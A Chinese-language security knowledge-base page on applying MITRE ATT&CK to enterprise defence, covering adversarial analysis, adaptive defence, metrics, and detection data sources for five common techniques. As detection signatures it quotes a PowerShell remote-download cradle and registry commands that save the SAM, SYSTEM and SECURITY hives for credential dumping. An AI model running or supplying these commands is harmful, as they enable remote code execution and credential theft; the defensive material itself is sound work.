---
title: MITRE ATT&CK框架在企业防护中的应用实践
description: 基于安全客2019年第四季度季刊《ATT&CK与企业防护》专题内容，系统梳理MITRE ATT&CK框架在企业防护中的核心方法论：对抗性分析、自适应防御体系落地、数据驱动安全运营等实战应用，汇聚安恒AiLPHA实验室、工业互联网安全应急响应中心、星云实验室、TSRC、ASRC等20余家安全平台的优质技术实践。补充ISC
  2020青藤云安全COO程度关于ATT&CK高频攻击技术（Valid Account、PowerShell、Masquerading、Credential Dumping、Scheduled
  Task）的入侵分析与检测数据源深度解析。
category: program-analysis
tags:
- MITRE ATT&CK
- 企业防护
- 对抗性分析
- 自适应防御
- 数据驱动安全运营
- 威胁情报
- 红蓝对抗
- 安全客季刊
- ISC 2020
- 青藤云安全
- Valid Account
- PowerShell
- Masquerading
- Credential Dumping
- Scheduled Task
date: '2020-01-07'
updated: '2026-11-22'
---

## 概述

MITRE ATT&CK（Adversarial Tactics, Techniques, and Common Knowledge）是一个全球可访问的知识库，基于真实观测到的网络攻击行为，对抗击技术和战术进行结构化、数据化描述。安全客2019年第四季度季刊以"**ATT&CK与企业防护**"为核心主题，汇集六篇ATT&CK专题文章及安全研究、漏洞分析、政企安全、随笔杂谈等五大方向技术内容，累计下载量超75万次，成为国内安全社区系统落地ATT&CK框架的重要参考资料。

> **核心价值**：ATT&CK让攻击手法有了一致性的标准，是结构化认知对抗的重要基础，是新一代以数据/情报驱动的安全体系的重要组成部分。通过对抗性分析，进一步推动自适应的、弹性的防御体系落地。

## 季刊核心内容架构

### ATT&CK专题文章（六篇）

季刊重点收录六篇ATT&CK深度实践文章，覆盖从理论建模到工程落地的完整链路：

| 文章方向 | 核心关注点 | 典型应用场景 |
|---------|-----------|-------------|
| ATT&CK矩阵与企业威胁建模 | 战术/技术映射、攻击路径建模 | 威胁建模、红蓝对抗规划 |
| 基于ATT&CK的检测规则体系构建 | 技术覆盖率量化、规则优先级排序 | SIEM规则开发、检测能力评估 |
| ATT&CK驱动的红队演练实战 | 战术组合、规避检测技术选型 | 红队行动、HVV护网演练 |
| 企业级ATT&CK知识库建设 | 本地化技术标签、情报关联分析 | 威胁情报平台、态势感知 |
| 自适应防御体系中的ATT&CK应用 | 动态调整防御策略、弹性响应 | 自适应安全架构、主动防御 |
| 数据驱动的ATT&CK运营度量 | 覆盖率指标、投入产出比分析 | 安全运营度量、预算决策支持 |

### 五大热点技术方向

除ATT&CK专题外，季刊同步收录以下方向优质内容：

1. **安全研究** - 前沿漏洞挖掘、逆向分析、二进制利用技术
2. **漏洞分析** - 热点CVE深度复现、利用链构造、缓解方案
3. **政企安全** - 等保合规、关键基础设施防护、行业最佳实践
4. **随笔杂谈** - 安全职业发展、团队建设、行业趋势思考
5. **工具实战** - 开源工具改造、自动化平台建设、工程化落地

## 核心方法论沉淀

### 对抗性分析

**定义**：基于ATT&CK矩阵，从攻击者视角重构入侵路径，识别防御盲区。

**实施步骤**：
- **战术层映射**：将观测到的IOC/攻击行为映射至ATT&CK 14大战术（初始访问、执行、持久化、权限提升、防御规避、凭证获取、发现、横向移动、收集、命令与控制、外泄、影响等）
- **技术层溯源**：细化至具体技术（T编号）及子技术，构建攻击链完整视图
- **对抗仿真**：基于[[0x727-cobalt-strike-aggressor-script-toolkit]]、[[covenant-c2-framework-analysis]]等C2框架，复现APT组织典型TTPs
- **差距分析**：对比现有检测规则覆盖率，输出防御薄弱环节清单

**工程化支撑**：
- [[arl-continuous-asset-monitoring-fingerprint-detection]] 持续化资产监控与指纹识别，支撑攻击面可视化
- [[quake-aggregation-analysis-enhancement]] 聚合分析功能，从单纯数量统计转向多维度分类聚合画像
- [[src-asset-collection-vulnerability-hunting-workflow]] SRC漏洞挖掘全流程方法论，覆盖在线枚举、自建爆破、持续化监控

### 自适应防御体系落地

**核心理念**：防御体系需具备感知-决策-响应闭环，根据威胁情报动态调整防护策略。

**四大能力域**：

| 能力域 | 关键技术 | ATT&CK映射价值 |
|-------|---------|--------------|
| **威胁感知** | 流量分析、EDR遥测、蜜罐诱捕、[[360-quake-attacker-oriented-features]]网络空间测绘 | 实时映射攻击技术至ATT&CK矩阵，生成动态威胁画像 |
| **智能研判** | [[bazarloader-conti-ransomware-technical-analysis]]威胁情报关联、[[deep-protocol-feature-analysis]]深度协议特征分析、AI辅助归因 | 基于ATT&CK语义关联多源告警，降低误报率，提升研判效率 |
| **动态响应** | [[c2-redirectors-malleable-c2-profiles]]C2基础设施隐匿对抗、[[internal-network-pivoting-techniques]]内网横向移动阻断、自动化编排剧本 | 针对特定战术/技术部署定向缓解措施，实现战术级响应 |
| **持续验证** | [[xd-security-blue-team-defense]]蓝队防御体系、[[xd-security-awd-competition-strategies]]AWD攻防兼备实战、BAS（Breach and Attack Simulation） | 以ATT&CK覆盖率为核心指标，持续验证防御有效性 |

**落地参考架构**：
```
威胁情报平台 → ATT&CK标签化 → 检测规则引擎 → SOAR编排响应 → 效果度量反馈 → 规则迭代优化
     ↑                                                                        ↓
     ←←←←←←←←←←←←←←←←←←←←←←←←← 闭环 ←←←←←←←←←←←←←←←←←←←←←←←←←←←←←←←←
```

### 数据驱动安全运营

**度量指标体系**：

| 维度 | 核心指标 | 计算方法 | 业务含义 |
|-----|---------|---------|---------|
| **覆盖度** | 战术覆盖率、技术覆盖率、子技术覆盖率 | 已部署检测规则对应技术数 / ATT&CK矩阵总技术数 | 防御体系对已知攻击手法的感知广度 |
| **有效性** | 真阳性率、平均检测时间(MTTD)、平均响应时间(MTTR) | 实战/演练中触发的有效告警 / 总告警数 | 检测规则质量与响应流程效率 |
| **投入产出** | 单技术规则开发成本、规则生命周期价值、误报处理成本 | 规则开发维护人力成本 / 该规则拦截的实际损失规避值 | 安全预算分配决策依据 |
| **成熟度** | CMMI模型适配、ATT&CK成熟度模型等级 | 参照MITRE ATT&CK Defender成熟度模型评估 | 组织防御能力演进路线图定位 |

**运营闭环**：
1. **基线建设** - 基于[[jumbo-internal-penetration-cheatsheet]]内网渗透实战清单，建立最小化检测规则集
2. **红队验证** - 利用[[redteam-hw-opsec-guidelines]]红队演练守则，开展实战化对抗测试
3. **差距量化** - 输出ATT&CK热力图，标识高风险未覆盖技术
4. **优先级排序** - 结合威胁情报（如[[0x6270-hvv-vulnerability-threat-intelligence]]HVV漏洞威胁情报）、资产关键性、攻击可能性，制定规则开发迭代计划
5. **效果复盘** - 定期产出安全运营周报/月报，关联[[security-writeup-digest-curation-practices]]知识沉淀框架

## ISC 2020 青藤云安全 ATT&CK 高频攻击技术深度分析

### 背景

2020年8月13-16日，第八届互联网安全大会（ISC 2020）技术日期间，青藤云安全COO 程度以“ATT&CK高频攻击技术的分析与检测”为议题，围绕ATT&CK技术使用频率、攻击技术检测分析框架、ATT&CK技术需要收集的数据类型频率分布、ATT&CK数据源与事件日志，对**Valid Account、PowerShell、Masquerading、Credential Dumping、Scheduled Task**五大高频攻击技术进行了深度探讨。该分享基于真实攻击观测数据，将ATT&CK框架与检测工程化落地相结合，为企业构建威胁检测体系提供了实战化参考。

### Valid Account 攻击 (T1078)

**ATT&CK映射**：初始访问、持久化、权限提升、防御规避

#### 入侵分析
攻击者通过以下方式获取有效账户凭证：
- 利用漏洞获取凭证访问权限
- 社会工程学侦查获取用户名/密码/证书
- 目标账户分类：**默认账户**、**本地账户**、**域账户**

攻击者常将获取的邮箱账号作为持久化手段，直接登录系统后创建隐藏账号维持长期访问。

#### 检测数据源与分析
| 检测维度 | 关键数据源 | 说明 |
|---------|-----------|------|
| **异常登录** | 账号变更事件、异常登录事件 | 监测非正常时间/地点登录 |
| **账号变更** | 账号变更事件 | 监测账号新增、修改操作 |
| **进程行为** | 进程监控、进程命令行参数、API监控、PowerShell日志 | Windows监控LSASS.exe创建日志、PowerSploit Invoke-Mimikatz模块、域控制器DCSync复制请求、网络协议异常复制请求；Linux监控/proc/maps文件访问、AuditD进程监控 |

**关联页面**：[[credential-stuffing-password-hygiene]] 凭证填撞攻击链、[[windows-scheduled-task-persistence-techniques]] Windows计划任务持久化、[[schtask-persistence-tool]] SchTask持久化工具

### PowerShell 攻击 (T1059.001)

**ATT&CK映射**：执行、防御规避

#### 入侵分析
攻击者利用PowerShell执行信息发现、恶意代码执行等操作，主要三种绕过方式：
1. **本地执行**：上传 `.ps1` 脚本，在cmd环境下本地执行
2. **隐藏执行**：本地隐藏绕过权限执行脚本
3. **远程下载**：使用 `IEX (New-Object Net.WebClient).DownloadString('URL')` 下载远程脚本绕过执行策略

#### 检测数据源与分析
| 检测维度 | 关键数据源 | 说明 |
|---------|-----------|------|
| **执行策略篡改** | PowerShell日志、Windows注册表、文件监控 | 监控攻击者通过注册表/命令行自定义执行策略 |
| **程序集加载** | 加载的DLL、DLL监控、进程监控、进程命令行参数 | 监控 `System.Management.Automation.dll` 等PowerShell核心程序集的异常加载（异常进程名/路径） |
| **脚本执行细节** | PowerShell日志、进程命令行参数 | 记录脚本块日志、模块日志、转录日志，补充数据分析平台 |

**关联页面**：[[argument-spoofing-edr-evasion]] 参数欺骗对抗EDR、[[inceptor-av-edr-evasion-framework]] Inceptor免杀框架、[[shellcode-analysis-techniques]] Shellcode分析技术、[[cobalt-strike-powershell-stager-analysis]] Cobalt Strike PowerShell Stager分析

### Masquerading 伪装攻击 (T1036)

**ATT&CK映射**：防御规避

#### 入侵分析
攻击者通过操纵合法或恶意可执行文件的名称/位置逃避防御监控。典型手法：
- 将恶意exe重命名为 `svchost.exe` 并放置在非系统目录运行
- 利用RTLO（Right-to-Left Override）字符欺骗文件名显示

#### 检测数据源与分析
| 检测维度 | 关键数据源 | 说明 |
|---------|-----------|------|
| **文件完整性** | 文件监控、二进制文件元数据 | 收集文件哈希对比预期值；监控已知名称文件出现在异常路径；补丁/更新外的文件修改 |
| **PE元数据一致性** | 二进制文件元数据、进程监控 | 对比磁盘文件名与PE元数据（InternalName、OriginalFilename、ProductName）是否匹配 |
| **RTLO检测** | 文件监控 | 检测文件名中的RTLO字符（`\u202E`、`[U+202E]`、`%E2%80%AE`），确保分析工具不解释RTLO而打印真实文件名 |

**关联页面**：[[phantom-dll-hollowing-technique]] 幽灵DLL空洞化、[[process-injection-tampering-techniques]] 进程注入篡改技术、[[aceldr-technical-analysis]] PE内存执行技术

### Credential Dumping 凭证转储 (T1003)

**ATT&CK映射**：凭证获取

#### 入侵分析
攻击者转储LSASS.exe内存进行离线凭证窃取，常用工具：
- **系统工具**：Windows任务管理器、ProcDump
- **专用工具**：Mimikatz、Cain、creddump7（处理SAM数据库提取哈希）

#### 检测数据源与分析
| 检测维度 | 关键数据源 | 说明 |
|---------|-----------|------|
| **PowerShell特征** | PowerShell日志、进程命令行参数、进程监控、API监控 | 强特征：PowerShell执行时使用 `-execbypass` 绕过执行策略 |
| **命令行特征** | 进程监控、进程命令行参数 | 监控 `mimikatz`、`reg save HKLM\sam sam`、`reg save HKLM\system system`、`reg save HKLM\security security` 等特征命令 |

**关联页面**：[[mimikatz-sekurlsa-pth-internals]] Mimikatz Pass-the-Hash内存补丁、[[mimikatz-source-code-architecture-golden-ticket-audit]] Mimikatz源码架构、[[ppl-injection-createprocess-bof-fix]] PPL注入、[[windows-token-nerfing-pplguard-trusted-labels]] Windows Token Nerfing、[[memory-scanning-tools-evasion-techniques]] 内存扫描对抗

### Scheduled Task 计划任务 (T1053.005)

**ATT&CK映射**：持久化、权限提升、执行

#### 入侵分析
攻击者使用 `at`、`schtasks`、Windows任务计划程序在指定时间执行程序/脚本：
- 支持RPC远程执行（需文件和打印机共享开放、目标为Administrators组成员）
- 可实现持久化、获取SYSTEM权限、在指定账户上下文运行进程
- Windows下管理员权限创建计划任务的典型命令特征

#### 检测数据源与分析
| 检测维度 | 关键数据源 | 说明 |
|---------|-----------|------|
| **任务创建事件** | Windows事件日志 | 监控事件ID 4698（计划任务创建）、4699/4700/4701/4702（任务删除/启用/禁用/更新） |
| **进程命令行** | 进程监控、进程命令行参数 | 监控 `schtasks.exe /create`、`at.exe` 等创建任务的操作命令 |

**关联页面**：[[windows-scheduled-task-persistence-techniques]] Windows计划任务持久化高阶技巧、[[schtask-persistence-tool]] 0x727 SchTask工具、[[jumbo-internal-penetration-cheatsheet]] 内网渗透备忘录（含at/schtasks横向移动）

### 总结：威胁狩猎系统工程化公式

程度总结：**威胁狩猎系统 = 高质量数据 + 异构数据源的连接 + 强大的分析引擎 + 灵活的分析语言**

这五大高频技术的检测数据源覆盖了：**Windows事件日志、Sysmon、PowerShell日志、ETW、EDR遥测、网络流量、文件系统审计、注册表监控、API调用监控、Linux AuditD**等核心数据平面。工程化落地需解决数据标准化、关联分析、规则全生命周期管理等问题。

## 典型应用场景与案例引用

### 场景一：HVV护网行动/红蓝对抗备战

- **蓝队视角**：部署[[360-quake-attacker-oriented-features]]五大实战能力（蜜罐排除、批量检索、指纹深度识别、聚合分析、IP归属查询），构建基于ATT&CK的侦察规避、资产收集、指纹识别、态势研判完整作战链路
- **红队视角**：参考[[0x6270-penetration-test-case-study-2023]]安服实战攻击链（SQL注入→xp_cmdshell→Cobalt Strike上线→提权→影子用户/SOCKS代理→内网扫描→横向移动），映射ATT&CK技术编号，评估规避检测可行性
- **工具链支撑**：[[cobalt-strike-external-c2-smb-beacon]]SMB Beacon隐蔽通信、[[frp内网渗透应用]]多级隧道穿透、[[pystinger-socks4-proxy-webshell-pivoting]]Webshell代理转发

### 场景二：勒索软件/APT攻击溯源与阻断

- **溯源分析**：[[bazarloader-conti-ransomware-technical-analysis]]Conti勒索组织BazarLoader投递链、持久化、C2通信、内网渗透全链路映射ATT&CK矩阵
- **基础设施关联**：[[360-quake-extended-threat-intelligence-application]]通过HTTP响应指纹关联批量发现C2服务器，[[cobalt-strike-beacon-staging-server-quake-scanning]]主动测绘Cobalt Strike Staging Server
- **阻断响应**：[[named-pipe-smb-detection-sysmon]]基于Sysmon Event ID 17/18检测命名管道创建/连接，[[smb-named-pipe-c2-communication]]SMB命名管道C2通信检测与缓解

### 场景三：供应链攻击应急响应

- **资产测绘**：[[solarwinds-supply-chain-quake-asset-mapping]]利用360 Quake全网测绘SolarWinds Orion遗留资产、版本分布、WebShell后门排查
- **固件供应链**：[[firmware-component-reuse-risk-analysis]]BusyBox/OpenSSL组件复用导致的连锁风险，[[firmwaretotal-iot-firmware-analysis-platform]]自动化固件分析平台评估影响面
- **IoT设备防护**：[[iot-firmware-backdoor-detection-analysis]]隐蔽后门模式识别，[[iot-firmware-security-issue-taxonomy]]六大通用安全问题分类体系

### 场景四：云原生/容器环境防护

- **K8s攻防**：[[kubernetes-penetration-testing]]核心组件未授权访问漏洞复现、[[docker-container-security-fundamentals]]容器逃逸、凭据窃取、Master节点隔离绕过
- **内存对抗**：[[memory-scanning-tools-evasion-techniques]]主流内存扫描工具检测原理与UDRL规避实现（FOLIAGE、Ekko、AceLdr、Inceptor）
- **免杀框架**：[[inceptor-av-edr-evasion-framework]]完整工作流（Shellcode转换、编码混淆、AMSI/WLDP/ETW/沙箱绕过、Full Unhooking、Direct Syscalls）

## 工程化落地建议

### 组织能力建设

| 阶段 | 核心任务 | 关键产出 | 参考资源 |
|-----|---------|---------|---------|
| **初始级** | 建立ATT&CK认知基线、部署基础检测规则 | 战术覆盖率>60%、核心资产EDR覆盖 | [[anquanke-2019-q4-quarterly]]季刊专题文章、MITRE官方文档 |
| **管理级** | 规范化运营流程、引入威胁情报关联 | 技术覆盖率>80%、MTTD<4小时 | [[xd-security-pentest-course-curriculum]]渗透测试系统课程、[[security-team-hc-planning-work-quantification]]团队建设方法论 |
| **定量级** | 度量驱动决策、自动化编排响应 | 子技术覆盖率>50%、MTTR<1小时 | [[security-tool-update-202104]]核心工具版本迭代、SOAR平台建设 |
| **优化级** | 持续验证与自适应进化、红蓝常态化对抗 | 成熟度模型L4/L5、攻防对抗胜率量化 | [[xd-security-awd-competition-strategies]]AWD攻防策略、[[redteam-hw-opsec-guidelines]]红队OPSEC守则 |

### 技术栈选型参考

| 领域 | 推荐方案 | ATT&CK集成特性 |
|-----|---------|--------------|
| **威胁情报** | [[0x6270-knowledge-planet-team]]0x6270威胁情报、[[360-quake-wechat-archive-202011-202304]]360 Quake测绘情报 | 原生ATT&CK标签、STIX/TAXII格式支持 |
| **检测引擎** | Sigma规则、YARA-L、KQL、Splunk SPL | 规则元数据含ATT&CK TAG、支持MITRE ATT&CK Navigator可视化 |
| **端点防护** | [[inceptor-av-edr-evasion-framework]]对抗视角选型、商业EDR | 遥测字段映射ATT&CK数据源（DS编号） |
| **网络检测** | Zeek/Suricata+自定义脚本、NDR厂商方案 | 协议解析字段关联网络层技术（T1071、T1048等） |
| **编排自动化** | Cortex XSOAR、Shuffle、自研SOAR | 剧本节点标注ATT&CK阶段、支持动态调整响应动作 |
| **验证平台** | Caldera、Atomic Red Team、商业BAS | 预置ATT&CK技术测试用例、自动生成覆盖率报告 |

### 常见落地误区与对策

| 误区 | 表现 | 对策 |
|-----|------|------|
| **追求全覆盖** | 试图覆盖矩阵所有技术，资源分散、维护成本高 | 基于威胁画像与资产关键性，聚焦高风险技术（参考[[0x6270-hvv-vulnerability-threat-intelligence]]HVV重点漏洞方向） |
| **规则即检测** | 单纯堆砌规则数量，忽视上下文关联与误报治理 | 引入[[deep-protocol-feature-analysis]]深度协议特征、多维特征关联分析、AI辅助研判 |
| **静态部署** | 一次部署长期不更新，对抗新变种技术失效 | 建立[[security-vendor-incident-response-behavior]]负责任漏洞响应机制、周度规则评审、红队常态化验证 |
| **孤岛建设** | 安全工具间数据不互通，ATT&CK标签不统一 | 推行OpenCTI/STIX标准化、统一数据模型、打通威胁情报-检测-响应链路 |
| **忽视人才** | 过度依赖工具，缺乏对抗性分析人才 | 参考[[301-security-team-building-third-season]]五大安全人才画像、建立[[security-career-development-guide]]结构化学习路径 |

## 交叉引用知识图谱

### 核心框架页面
- [[anquanke-2019-q4-quarterly]] - 安全客2019 Q4季刊原文索引
- [[xd-security-blue-team-defense]] - XD安全蓝队防御体系（含ATT&CK框架蓝队映射方法论）
- [[xd-security-awd-competition-strategies]] - AWD攻防兼备赛制与ATT&CK框架引入

### 对抗性分析支撑
- [[jumbo-internal-penetration-cheatsheet]] - 实战内网渗透备忘录（技术命令速查与利用链索引）
- [[redteam-hw-opsec-guidelines]] - 红队演练全流程OPSEC守则
- [[0x727-cobalt-strike-aggressor-script-toolkit]] - Cobalt Strike Aggressor Script工具包（红队实战功能模块）
- [[covenant-c2-framework-analysis]] - Covenant C2框架架构解析（HTTP出口、SMB P2P网状通信）

### 自适应防御能力
- [[360-quake-attacker-oriented-features]] - 360 Quake红蓝对抗五大实战能力增强
- [[quake-aggregation-analysis-enhancement]] - 聚合分析功能深化（多维度分类聚合画像）
- [[arl-continuous-asset-monitoring-fingerprint-detection]] - ARL持续化资产监控与指纹识别
- [[src-asset-collection-vulnerability-hunting-workflow]] - SRC漏洞挖掘全流程方法论

### 数据驱动运营工具
- [[security-writeup-digest-curation-practices]] - 安全周报编译与知识沉淀方法论
- [[security-team-hc-planning-work-quantification]] - 安全团队HC规划与工作量化
- [[xd-security-pentest-course-curriculum]] - 渗透测试系统化课程体系（88天视频+文档+电子书）

### 威胁情报与溯源
- [[0x6270-hvv-vulnerability-threat-intelligence]] - HVV护网行动漏洞威胁情报汇总
- [[bazarloader-conti-ransomware-technical-analysis]] - Conti勒索组织BazarLoader技术深度分析
- [[threat-attribution-tracing-techniques]] - 威胁溯源与攻击归因技术体系
- [[360-quake-extended-threat-intelligence-application]] - 360 Quake批量发现C2基础设施实战

### 典型攻击链复现
- [[0x6270-penetration-test-case-study-2023]] - 安服项目实战完整攻击链（40+台主机拿下）
- [[shiro-internal-penetration-case-study]] - Shiro RCE初始访问到内网横向移动全链路
- [[listed-company-penetration-test-case-study]] - 房地产公司内网渗透（Web入口→C2对接→IoT/OT设备失陷）
- [[loan-company-penetration-test-case-study]] - 贷款公司堡垒机漏洞到管控906台服务器

### ISC 2020 五大高频技术关联页面
- [[credential-stuffing-password-hygiene]] - 凭证填撞/Valid Account相关
- [[windows-scheduled-task-persistence-techniques]] - Scheduled Task持久化
- [[schtask-persistence-tool]] - SchTask工具实现
- [[argument-spoofing-edr-evasion]] - PowerShell参数欺骗对抗
- [[inceptor-av-edr-evasion-framework]] - 免杀框架含PowerShell利用
- [[cobalt-strike-powershell-stager-analysis]] - CS PowerShell Stager分析
- [[phantom-dll-hollowing-technique]] - Masquerading相关DLL空洞化
- [[process-injection-tampering-techniques]] - 进程注入篡改含伪装技术
- [[aceldr-technical-analysis]] - PE内存执行含伪装加载
- [[mimikatz-sekurlsa-pth-internals]] - Credential Dumping核心工具Mimikatz原理
- [[mimikatz-source-code-architecture-golden-ticket-audit]] - Mimikatz源码深度
- [[ppl-injection-createprocess-bof-fix]] - PPL注入绕过凭证保护
- [[windows-token-nerfing-pplguard-trusted-labels]] - Token Nerfing对抗凭证保护
- [[memory-scanning-tools-evasion-techniques]] - 内存扫描对抗含凭证转储检测
- [[shellcode-analysis-techniques]] - Shellcode分析含凭证窃取载荷

## 版本演进与维护

| 版本 | 日期 | 核心更新 | 维护人 |
|-----|------|---------|-------|
| 1.0 | 2020-01-07 | 基于安全客2019 Q4季刊《ATT&CK与企业防护》专题创建，沉淀六大专题方向、五大热点领域、20+平台优质内容 | 知识库策展人 |
| 1.1 | 2024-XX-XX | 补充对抗性分析/自适应防御/数据驱动运营三大方法论、交叉引用现有100+技术页面、增加工程化落地建议与常见误区 | 知识库策展人 |
| 1.2 | 2025-XX-XX | **新增ISC 2020青藤云安全COO程度专题**：Valid Account、PowerShell、Masquerading、Credential Dumping、Scheduled Task五大高频攻击技术入侵分析与检测数据源深度解析，补充威胁狩猎系统工程化公式，完善五大技术的关联页面交叉引用 | 知识库策展人 |

---

> **延伸阅读**：安全客2019 Q4季刊原文可通过安全客APP下载阅读，季刊收录安恒AiLPHA实验室、工业互联网安全应急响应中心、星云实验室、TSRC、ASRC等20余家安全平台优质文章。2020年1月7日晚20:00，360灵腾安全实验室成员daiker在B站直播「域渗透之域内结构与概念」，配合季刊内容系统讲解域内结构概念、adfind查询、BloodHound使用等实战技术。ISC 2020大会更多技术日内容包括网络空间测绘（邓焕/华顺信安）、安全分析技术（杜元正/绿盟科技伏影实验室）、等保2.0与可信计算3.0（沈昌祥院士）等专题。

## 来源

- [360安全应急响应中心-201408-202303_096](../sources/360安全应急响应中心-201408-202303_096.md)
- [360数字安全-202001-202009_047](../sources/360数字安全-202001-202009_047.md)
